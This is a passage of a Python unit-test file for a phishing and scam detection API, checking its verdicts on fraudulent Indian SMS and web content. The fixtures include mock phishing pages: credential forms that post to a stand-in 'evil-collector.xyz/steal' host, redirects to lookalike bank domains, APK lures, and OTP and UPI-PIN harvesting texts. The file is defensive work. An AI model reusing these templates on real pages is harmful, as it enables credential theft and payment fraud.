        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_aq4_apk_with_otp_or_brand_impersonation_retains_scam_trap(self) -> None:
        class _FakeApkResp:
            status_code = 200
            headers = {
                "content-type": "application/vnd.android.package-archive",
                "content-disposition": 'attachment; filename="SBI_Update.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "SBI KYC Alert: Share your OTP and install https://sbi-kyc-apk.org/update",
            lambda _u: _FakeApkResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"])
        self.assertIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])

    def test_aq5_generic_zip_pdf_binary_responses_unaffected(self) -> None:
        class _FakeDocResp:
            def __init__(self, headers):
                self.status_code = 200
                self.headers = headers

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        official_pdf = self._post_with_mocked_redirect(
            "Read brochure at https://www.tcs.com/annual-report.pdf",
            lambda _u: _FakeDocResp({"content-type": "application/pdf"}),
        )
        self._assert_structured_evidence(official_pdf)
        self.assertEqual(official_pdf["verdict"], "SAFE")
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", official_pdf["reason_codes"])
        self.assertNotIn("APK_DISTRIBUTION_UNVERIFIED", official_pdf["reason_codes"])

        for url, hdrs in (
            ("https://docs-files.org/archive", {"content-type": "application/zip", "content-disposition": 'attachment; filename="docs.zip"'}),
            ("https://docs-files.org/bin", {"content-type": "application/octet-stream"}),
        ):
            unverified_doc = self._post_with_mocked_redirect(
                f"Download file from {url}",
                lambda _u, h=hdrs: _FakeDocResp(h),
            )
            self._assert_structured_evidence(unverified_doc)
            self.assertEqual(unverified_doc["verdict"], "UNKNOWN", msg=url)
            self.assertFalse(unverified_doc["extracted_urls"][0]["live_metadata"]["is_apk_download"], msg=url)

    def _post_with_mocked_html(self, message: str, html_body: str, status_code: int = 200) -> dict:
        class _FakeHtmlResp:
            def __init__(self) -> None:
                self.status_code = status_code
                self.headers = {"content-type": "text/html; charset=utf-8"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([html_body.encode("utf-8")])

        return self._post_with_mocked_redirect(message, lambda _u: _FakeHtmlResp())

    def test_ar1_html_password_login_and_hr_form_detected(self) -> None:
        html = (
            "<html><head><title>Employee Portal Login</title></head><body>"
            "<h2>Sign in to confirm annual bonus</h2>"
            "<form method='post' action='/submit'>"
            "<input type='text' name='emp_id' placeholder='Employee ID'>"
            "<input type='password' name='password' placeholder='Password'>"
            "</form></body></html>"
        )
        body = self._post_with_mocked_html(
            "Open https://portal-hr-check.org/login to view notice.",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertIn(body["verdict"], {"SCAM_TRAP", "SUSPICIOUS"})
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        flags = body["extracted_urls"][0]["lexical_flags"]
        self.assertIn("PAGE_PASSWORD_FORM", flags)
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ar2_html_otp_cvv_upi_pin_and_payment_prompts_detected(self) -> None:
        html = (
            "<html><head><title>Claim Cashback</title></head><body>"
            "<p>Enter your OTP and CVV to verify. Pay Rs. 10 to bonus@ybl and enter your UPI PIN to claim reward.</p>"
            "<form action='/claim'><input type='text' name='otp'><input type='password' name='upi_pin'></form>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Check https://cashback-claim-page.org/reward now.",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("UPI_PIN_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])
        flags = body["extracted_urls"][0]["lexical_flags"]
        self.assertIn("PAGE_OTP_HARVEST", flags)
        self.assertIn("PAGE_UPI_PIN_OR_PAYMENT", flags)
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ar3_html_brand_domain_mismatch_detected(self) -> None:
        html = (
            "<html><head><title>SBI YONO KYC Verification</title></head><body>"
            "<p>State Bank of India account update. Enter your password and OTP to avoid block.</p>"
            "<form action='/kyc'><input type='password' name='pwd'><input type='text' name='otp'></form>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Visit https://unverified-kyc-portal.org/start for details.",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("BRAND_IMPERSONATION", body["reason_codes"])
        self.assertIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])
        self.assertIn("PAGE_BRAND_MISMATCH", body["extracted_urls"][0]["lexical_flags"])

    def test_ar4_html_meta_js_redirect_cross_domain_form_and_apk_lure_detected(self) -> None:
        meta_html = (
            "<html><head><title>Redirecting</title>"
            "<meta http-equiv='refresh' content='0;url=https://sbi-kyc-login.xyz/auth'>"
            "</head><body>Please wait...</body></html>"
        )
        meta_body = self._post_with_mocked_html(
            "Open https://promo-redirect-host.org/go",
            meta_html,
        )
        self._assert_structured_evidence(meta_body)
        self.assertIn(meta_body["verdict"], {"SCAM_TRAP", "SUSPICIOUS"})
        self.assertIn("HTML_CLIENT_REDIRECT", meta_body["reason_codes"])
        self.assertIn("HTML_CLIENT_REDIRECT", meta_body["extracted_urls"][0]["lexical_flags"])

        js_cross_html = (
            "<html><head><title>Offer Form</title></head><body>"
            "<form action='https://evil-collector.xyz/steal'><input type='password' name='pass'></form>"
            "<script>window.location.href = 'https://evil-collector.xyz/next';</script>"
            "</body></html>"
        )
        js_body = self._post_with_mocked_html(
            "Open https://offer-portal-check.org/form",
            js_cross_html,
        )
        self._assert_structured_evidence(js_body)
        self.assertEqual(js_body["verdict"], "SCAM_TRAP")
        self.assertIn("CROSS_DOMAIN_FORM_ACTION", js_body["reason_codes"])
        self.assertIn("HTML_CLIENT_REDIRECT", js_body["reason_codes"])

        apk_html = (
            "<html><head><title>Festival Gift App</title></head><body>"
            "<p>Download the official app update: <a href='/files/reward-app.apk'>Download APK</a></p>"
            "</body></html>"
        )
        apk_body = self._post_with_mocked_html(
            "Check https://diwali-gift-app.org/get",
            apk_html,
        )
        self._assert_structured_evidence(apk_body)
        self.assertIn(apk_body["verdict"], {"SUSPICIOUS", "SCAM_TRAP"})
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", apk_body["reason_codes"])
        self.assertIn("HTML_APK_DOWNLOAD_LURE", apk_body["extracted_urls"][0]["lexical_flags"])

    def test_ar5_benign_official_search_festival_blog_warning_and_malformed_html_safe(self) -> None:
        official_search_html = (
            "<html><head><title>Flipkart Offers</title></head><body>"
            "<form action='/search'><input type='search' name='q' placeholder='Search products'></form>"
            "</body></html>"
        )
        official_body = self._post_with_mocked_html(
            "Check deals at https://www.flipkart.com/offers",
            official_search_html,
        )
        self._assert_structured_evidence(official_body)
        self.assertEqual(official_body["verdict"], "SAFE")
        self.assertNotIn("PAGE_PASSWORD_FORM", official_body["extracted_urls"][0]["lexical_flags"])

        blog_html = (
            "<html><head><title>Campus Diwali Blog</title></head><body>"
            "<p>Happy Diwali! Cultural night starts at 6 PM in the main auditorium.</p>"
            "</body></html>"
        )
        blog_body = self._post_with_mocked_html(
            "Read our Diwali celebration post at https://campus-blog.org/diwali",
            blog_html,
        )
        self._assert_structured_evidence(blog_body)
        self.assertEqual(blog_body["verdict"], "NEEDS_CONTEXT")

        warning_html = (
            "<html><head><title>Cyber Safety Tips</title></head><body>"
            "<p>Never share your OTP, CVV, or UPI PIN with anyone. Fraudsters may ask you to download .apk files.</p>"
            "</body></html>"
        )
        warning_body = self._post_with_mocked_html(
            "Read safety tips at https://safety-notes.org/tips",
            warning_html,
        )
        self._assert_structured_evidence(warning_body)
        self.assertEqual(warning_body["verdict"], "UNKNOWN")
        self.assertNotIn("PAGE_OTP_HARVEST", warning_body["extracted_urls"][0]["lexical_flags"])
        self.assertNotIn("PAGE_UPI_PIN_OR_PAYMENT", warning_body["extracted_urls"][0]["lexical_flags"])

        malformed_html = "<html><head><title>Broken<form action='///'><input type='text'<<<>>>>"
        malformed_body = self._post_with_mocked_html(
            "Open https://broken-html-site.org/page",
            malformed_html,
        )
        self._assert_structured_evidence(malformed_body)
        self.assertEqual(malformed_body["verdict"], "UNKNOWN")

    def test_as1_official_normal_search_and_same_domain_login_remain_safe(self) -> None:
        search_html = (
            "<html><head><title>Flipkart Offers</title></head><body>"
            "<form action='/search'><input type='search' name='q' placeholder='Search'></form>"
            "</body></html>"
        )
        b1 = self._post_with_mocked_html(
            "Check deals at https://www.flipkart.com/offers",
            search_html,
        )
        self._assert_structured_evidence(b1)
        self.assertEqual(b1["verdict"], "SAFE")
        self.assertEqual(b1["extracted_urls"][0]["destination_preview"]["open_safety"], "SAFE_TO_OPEN")

        same_domain_login = (
            "<html><head><title>Amazon Sign-In</title></head><body>"
            "<form method='post' action='/ap/signin'><input type='password' name='password'></form>"
            "</body></html>"
        )
        b2 = self._post_with_mocked_html(
            "Open https://www.amazon.in/ap/signin",
            same_domain_login,
        )
        self._assert_structured_evidence(b2)
        self.assertEqual(b2["verdict"], "SAFE")
        self.assertNotIn("PAGE_PASSWORD_FORM", b2["extracted_urls"][0]["lexical_flags"])

    def test_as2_official_active_credential_otp_harvesting_flagged(self) -> None:
        html = (
            "<html><head><title>Verify Account</title></head><body>"
            "<p>Enter your password and OTP to continue.</p>"
            "<form action='/submit'><input type='password' name='password'><input type='text' name='otp'></form>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Open https://www.amazon.in/verify-login to check",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_as3_official_cross_domain_credential_submission_flagged(self) -> None:
        html = (
            "<html><head><title>TCS Login</title></head><body>"
            "<form action='https://evil-collector.xyz/steal'><input type='password' name='password'></form>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Open https://www.tcs.com/portal-check",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("CROSS_DOMAIN_FORM_ACTION", body["reason_codes"])
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_as4_official_educational_otp_warning_remains_safe(self) -> None:
        html = (
            "<html><head><title>SBI Safety Tips</title></head><body>"
            "<p>Never share your OTP, CVV, or UPI PIN with anyone. SBI never asks for your password.</p>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Read safety tips at https://www.sbi.co.in/safety-tips",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "SAFE_TO_OPEN")
        self.assertNotIn("PAGE_OTP_HARVEST", body["extracted_urls"][0]["lexical_flags"])

    def test_as5_official_suspicious_external_redirect_and_apk_lure_flagged(self) -> None:
        redir_html = (
            "<html><head><title>Redirecting</title>"
            "<meta http-equiv='refresh' content='0;url=https://sbi-kyc-login.xyz/auth'>"
            "<script>window.location.href='https://evil-collector.xyz/next';</script>"
            "</head><body>Redirecting...</body></html>"
        )
        redir_body = self._post_with_mocked_html(
            "Open https://www.infosys.com/promo-redirect",
            redir_html,
        )
        self._assert_structured_evidence(redir_body)
        self.assertEqual(redir_body["verdict"], "SCAM_TRAP")
        self.assertEqual(redir_body["url_classification"], "MALICIOUS")
        self.assertIn("HTML_CLIENT_REDIRECT", redir_body["reason_codes"])
        self.assertEqual(redir_body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

        ext_apk_html = (
            "<html><head><title>Download</title></head><body>"
            "<a href='https://unverified-mirror.xyz/app.apk'>Download APK</a>"
            "</body></html>"
        )
        ext_apk_body = self._post_with_mocked_html(
            "Open https://www.flipkart.com/download-mirror",
            ext_apk_html,
        )
        self._assert_structured_evidence(ext_apk_body)
        self.assertIn(ext_apk_body["verdict"], {"SUSPICIOUS", "SCAM_TRAP"})
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", ext_apk_body["reason_codes"])

    def test_at1_malicious_meta_refresh_redirect_returns_lookalike_redirect_phishing(self) -> None:
        html = (
            "<html><head><title>Redirecting</title>"
            "<meta http-equiv='refresh' content='0;url=https://sbi-kyc.xyz/a'>"
            "</head><body>Redirecting...</body></html>"
        )
        body = self._post_with_mocked_html(
            "Go: https://www.infosys.com/go",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertGreaterEqual(body["risk_score"], 78.0)
        self.assertEqual(body["detected_trap_type"], "lookalike_redirect_phishing")
        self.assertIn("HTML_CLIENT_REDIRECT", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_at2_malicious_static_js_redirect_returns_lookalike_redirect_phishing(self) -> None:
        html = (
            "<html><head><title>Redirecting</title>"
            "<script>window.location.href='https://sbi-kyc-login.xyz/next';</script>"
            "</head><body>Please wait...</body></html>"
        )
        body = self._post_with_mocked_html(
            "Open https://www.infosys.com/promo-redirect",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "lookalike_redirect_phishing")
        self.assertIn("HTML_CLIENT_REDIRECT", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_at3_cross_domain_credential_form_returns_lookalike_redirect_phishing(self) -> None:
        html = (
            "<html><head><title>TCS Login</title></head><body>"
            "<form action='https://evil-collector.xyz/steal'><input type='password' name='password'></form>"
            "</body></html>"
        )
        body = self._post_with_mocked_html(
            "Open https://www.tcs.com/portal-check",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "lookalike_redirect_phishing")
        self.assertIn("CROSS_DOMAIN_FORM_ACTION", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_at4_suspicious_tld_with_phishing_evidence_returns_lookalike_redirect_phishing(self) -> None:
        html = "<html><head><title>Festival Offer</title></head><body><p>Claim now</p></body></html>"
        body = self._post_with_mocked_html(
            "Verify your Flipkart Diwali gift at https://flipkart-diwali-gift.xyz/claim",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "lookalike_redirect_phishing")
        self.assertIn("SUSPICIOUS_TLD", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_at5_existing_fake_internship_scam_retains_category(self) -> None:
        html = "<html><head><title>Internship Registration</title></head><body><p>Pay fee to confirm</p></body></html>"
        body = self._post_with_mocked_html(
            "Selected for internship! Pay Rs. 999 registration fee to verify@ybl at https://intern-offer-desk.xyz/pay",
            html,
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])

    def test_au1_parcel_payment_demand_classified_as_payment_trap_not_phishing(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "India Post alert: Your parcel is held at customs. Pay Rs. 25 redelivery fee immediately to avoid return."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertNotIn("lookalike_redirect_phishing", body["detected_trap_type"])

    def test_au2_employee_credential_phishing_classified_as_otp_credential_scam(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "HR Bonus Notice: Confirm your annual bonus by logging in with your Employee ID and password immediately."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])

        body_url = self._post_with_mocked_html(
            "HR Bonus Notice: Confirm your annual bonus by logging in with your Employee ID and password at https://hr-bonus-desk.org/login",
            "<html><head><title>Bonus Login</title></head><body><p>Sign in</p></body></html>",
        )
        self._assert_structured_evidence(body_url)
        self.assertEqual(body_url["verdict"], "SCAM_TRAP")
        self.assertEqual(body_url["detected_trap_type"], "otp_credential_scam")

    def test_au3_festival_gift_voucher_processing_fee_not_recruitment(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "Congratulations! You are selected for a Diwali gift voucher. Pay Rs. 99 processing fee to claim your prize now."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertNotEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertIn("PRIZE_CASHBACK_BAIT", body["reason_codes"])
        self.assertIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])

    def test_au4_genuine_hr_announcement_with_no_credential_required_is_safe(self) -> None:
        text = (
            "Dear Employees,\n\n"
            "Our HR department is pleased to announce the annual performance bonus for eligible employees. "
            "The bonus will be credited automatically through the regular payroll process. "
            "No registration, payment, external link, password or OTP verification is required.\n\n"
            "Please contact your internal HR team if you have questions.\n\n"
            "Regards,\nHuman Resources"
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": text})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SAFE")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertNotIn("AMBIGUOUS_CREDENTIAL_MENTION_MISSING_INTENT", body["reason_codes"])

    def test_au5_boundary_active_otp_after_no_fee_notice_still_scam_trap(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "No registration fee is required. Share your OTP immediately to claim your bonus."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])

    def test_av1_url_matter_invalid_labels_rejected_with_400_and_no_mutation(self) -> None:
        with self._isolated_url_matter_env() as tmp_root:
            tmp_data = tmp_root / "url_matter_dataset.json"
            before_bytes = tmp_data.read_bytes()
            for bad_label in ("invalid", "high_risk", "", 2, -1, 0.5, None):
                resp = self.client.post(
                    "/api/ml/train-url-matter",
                    json={"text": "Invalid label probe message", "label": bad_label},
                )
                self.assertEqual(resp.status_code, 400, msg=f"bad_label={bad_label!r}: {resp.text}")
            self.assertEqual(tmp_data.read_bytes(), before_bytes)

    def test_av2_url_matter_valid_labels_accepted_in_isolated_env(self) -> None:
        with self._isolated_url_matter_env():
            for idx, (lbl, expected) in enumerate(
                [(0, 0), (1, 1), (False, 0), (True, 1), ("SAFE", 0), ("SCAM", 1), ("phishing", 1)]
            ):
                resp = self.client.post(
                    "/api/ml/train-url-matter",
                    json={
                        "text": f"https://valid-label-probe-{idx}.example/check",
                        "label": lbl,
                    },
                )
                self.assertEqual(resp.status_code, 200, msg=f"lbl={lbl!r}: {resp.text}")
                self.assertEqual(resp.json()["label"], expected)

    def test_av3_url_matter_invalid_label_never_coerced_to_safe_in_normalize(self) -> None:
        from engines.url_matter_classifier import _normalize_label

        for bad in ("unknown", "safe_ish", "", None, 2, -1, 0.5, float("nan")):
            with self.assertRaises(ValueError, msg=f"Should reject {bad!r}"):
                _normalize_label(bad)

    def test_aw1_atomic_dataset_write_and_temp_cleanup(self) -> None:
        from engines.url_matter_classifier import _atomic_write_json

        with tempfile.TemporaryDirectory() as tmp_dir:
            tmp_root = Path(tmp_dir)
            target = tmp_root / "dataset.json"
            initial = [{"text": "initial safe sample", "label": 0}]
            _atomic_write_json(target, initial)
            self.assertEqual(json.loads(target.read_text(encoding="utf-8")), initial)
            self.assertEqual(list(tmp_root.glob("*.tmp")), [])

            # Simulated write failure must preserve existing JSON and clean up temp files
            with mock.patch("engines.url_matter_classifier.json.dump", side_effect=RuntimeError("disk full")):
                with self.assertRaises(RuntimeError):
                    _atomic_write_json(target, [{"text": "corrupt", "label": 1}])
            self.assertEqual(json.loads(target.read_text(encoding="utf-8")), initial)
            self.assertEqual(list(tmp_root.glob("*.tmp")), [])

    def test_aw2_model_and_metrics_atomic_promotion_and_backup(self) -> None:
        with self._isolated_url_matter_env() as tmp_root:
            orig_model_bytes = (tmp_root / "url_matter_model.joblib").read_bytes()
            res = train_on_url_matter_feedback(
                text="https://atomic-promote-probe.example/login",
                label=1,
            )
            self.assertEqual(res["status"], "retrained")
            self.assertTrue((tmp_root / "url_matter_model.joblib").exists())
            self.assertTrue((tmp_root / "url_matter_metrics.json").exists())
            self.assertTrue((tmp_root / "url_matter_model.joblib.bak").exists())
            self.assertEqual((tmp_root / "url_matter_model.joblib.bak").read_bytes(), orig_model_bytes)
            self.assertEqual(list(tmp_root.glob("*.tmp")), [])

    def test_aw3_invalid_candidate_or_heldout_leakage_prevents_promotion(self) -> None:
        with self._isolated_url_matter_env() as tmp_root:
            tmp_data = tmp_root / "url_matter_dataset.json"
            tmp_model = tmp_root / "url_matter_model.joblib"
            tmp_metrics = tmp_root / "url_matter_metrics.json"
            before_data = tmp_data.read_bytes()
            before_model = tmp_model.read_bytes()
            before_metrics = tmp_metrics.read_bytes()

            # Held-out leakage must reject promotion and restore dataset
            with mock.patch(
                "engines.url_matter_classifier.evaluate_url_matter_on_heldout",
                return_value={"accuracy": 1.0, "leakage_overlap_count": 1},
            ):
                with self.assertRaises(ValueError):
                    train_on_url_matter_feedback(
                        text="https://leakage-probe-url.example/check",
                        label=1,
                    )
            self.assertEqual(tmp_data.read_bytes(), before_data)
            self.assertEqual(tmp_model.read_bytes(), before_model)
            self.assertEqual(tmp_metrics.read_bytes(), before_metrics)
            self.assertEqual(list(tmp_root.glob("*.tmp")), [])

    def test_ax1_genuine_complimentary_gift_hamper_announcement_safe_without_bait(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": (
                    "Dear Employees, our HR team invites all staff to collect their complimentary gift hamper "
                    "from the campus reception desk this Friday. No registration fee or OTP is required."
                )
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SAFE")
        self.assertNotIn("PRIZE_CASHBACK_BAIT", body["reason_codes"])
        self.assertNotIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertFalse(any("lottery bait" in d.lower() for d in body["detected_evidence"]))
        self.assertFalse(any("payment demand" in d.lower() for d in body["detected_evidence"]))

    def test_ax2_genuine_announcement_no_registration_fee_required_safe(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": (
                    "Annual Day Notice: All students can collect their complimentary gift hamper at Block A. "
                    "No external link, OTP, or registration fee is required, and registration fee is not charged."
                )
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SAFE")
        self.assertNotIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertNotIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")

    def test_ax3_actual_fake_gift_reward_requiring_upfront_processing_fee(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "Congratulations! You won a complimentary Diwali gift hamper. Pay Rs. 149 processing fee immediately to claim."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("PRIZE_CASHBACK_BAIT", body["reason_codes"])
        self.assertIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])

    def test_ax4_fake_cashback_reward_bait_requesting_payment_or_credentials(self) -> None:
        resp = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "Claim your Rs. 2,500 cashback reward now by entering your 4-digit UPI PIN."
            },
        )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("PRIZE_CASHBACK_BAIT", body["reason_codes"])
        self.assertIn("UPI_PIN_HARVESTING_REQUEST", body["reason_codes"])

    def test_ax5_genuine_company_announcement_contrasted_with_suspicious_reward(self) -> None:
        safe_body = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "HR Update: Employees may collect their complimentary gift hamper from Floor 2 reception today."
            },
        ).json()
        scam_body = self.client.post(
            "/api/scan/url-matter",
            json={
                "text": "Congratulations! Claim your free gift hamper now at https://festive-prize-claim.xyz/win and share OTP."
            },
        ).json()
        self._assert_structured_evidence(safe_body)
        self._assert_structured_evidence(scam_body)
        self.assertEqual(safe_body["verdict"], "SAFE")
        self.assertNotIn("PRIZE_CASHBACK_BAIT", safe_body["reason_codes"])
        self.assertEqual(scam_body["verdict"], "SCAM_TRAP")
        self.assertIn("PRIZE_CASHBACK_BAIT", scam_body["reason_codes"])
        self.assertIn("OTP_HARVESTING_REQUEST", scam_body["reason_codes"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
